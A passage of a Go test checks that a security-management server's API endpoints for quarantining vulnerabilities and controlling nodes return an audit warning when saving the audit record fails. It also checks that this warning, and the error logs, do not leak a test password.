	ctx := context.Background()
	fs := &failingMutationStore{MemoryStore: store.NewMemoryStore()}
	defer fs.Close()
	fs.failSaveAction.Store(true)

	now := time.Now().UTC()
	_ = fs.UpsertVuln(ctx, &core.VulnFinding{
		ID: "v-warn-1", NodeID: "edge-1", CVE: "CVE-2026-7777", Pkg: "nginx", Service: "nginx", Status: core.VulnStatusOpen,
	})
	node := core.NodeInfo{
		ID: "edge-1", Name: "edge-1", Status: core.NodeStatusTampered, BinarySHA256: "abc123", LastHeartbeat: now, UpdatedAt: now,
	}
	_ = fs.UpsertNode(ctx, &node)

	var logBuf bytes.Buffer
	origLogger := slog.Default()
	slog.SetDefault(slog.New(slog.NewJSONHandler(&logBuf, &slog.HandlerOptions{Level: slog.LevelError})))
	defer slog.SetDefault(origLogger)

	cfg := config.DefaultConfig()
	cfg.Web.AuthToken = "audit-warn-tok"
	srv := New(Deps{
		Config:           cfg,
		Store:            fs,
		HubDispatcher:    &stubRePinHub{node: node},
		CloudController:  stubOKCloud{},
		DisableServiceFn: func(context.Context, string, string) error { return nil },
		RestoreServiceFn: func(context.Context, string, string) error { return nil },
	})
	defer srv.Close()
	ts := httptest.NewServer(srv.Handler())
	defer ts.Close()

	cases := []struct {
		name   string
		method string
		path   string
		body   any
	}{
		{"quarantine_vuln", http.MethodPost, "/api/vulns/v-warn-1/quarantine", nil},
		{"restore_vuln", http.MethodPost, "/api/vulns/v-warn-1/restore", nil},
		{"set_cloud_binding", http.MethodPut, "/api/nodes/edge-1/cloud", map[string]any{"provider": "hetzner", "instance_id": "12345"}},
		{"cloud_action", http.MethodPost, "/api/nodes/edge-1/cloud", map[string]any{"action": "firewall_lock"}},
		{"node_repin", http.MethodPost, "/api/nodes/edge-1/repin", map[string]any{}},
		{"node_unquarantine", http.MethodPost, "/api/nodes/edge-1/unquarantine", map[string]any{}},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			resp := doReq(t, tc.method, ts.URL+tc.path, "audit-warn-tok", tc.body)
			var out map[string]any
			if err := json.NewDecoder(resp.Body).Decode(&out); err != nil {
				t.Fatalf("decode response: %v", err)
			}
			resp.Body.Close()
			if resp.StatusCode != http.StatusOK {
				t.Fatalf("%s %s status = %d, want 200 (body=%+v)", tc.method, tc.path, resp.StatusCode, out)
			}
			warn, _ := out["audit_warning"].(string)
			if strings.TrimSpace(warn) == "" {
				t.Fatalf("%s %s missing audit_warning on SaveAction failure: %+v", tc.method, tc.path, out)
			}
			if strings.Contains(warn, "SecretPass99") {
				t.Fatalf("%s %s audit_warning leaked password: %q", tc.method, tc.path, warn)
			}
		})
	}

	// Verify structured slog.Error output was emitted and redacted.
	logged := logBuf.String()
	if !strings.Contains(logged, `"level":"ERROR"`) || !strings.Contains(logged, "failed to persist audit action") {
		t.Fatalf("expected slog.Error entry for failed audit action, got: %s", logged)
	}
	if strings.Contains(logged, "SecretPass99") {
		t.Fatalf("slog.Error leaked secret password: %s", logged)
	}

	// Verify audit_warning is omitted when SaveAction succeeds.
	fs.failSaveAction.Store(false)
	okResp := doReq(t, http.MethodPost, ts.URL+"/api/vulns/v-warn-1/quarantine", "audit-warn-tok", nil)
	var okOut map[string]any
	_ = json.NewDecoder(okResp.Body).Decode(&okOut)
	okResp.Body.Close()
	if okResp.StatusCode != http.StatusOK {
		t.Fatalf("quarantine ok status = %d, want 200", okResp.StatusCode)
	}
	if _, present := okOut["audit_warning"]; present {
		t.Fatalf("unexpected audit_warning when SaveAction succeeded: %+v", okOut)
	}
}
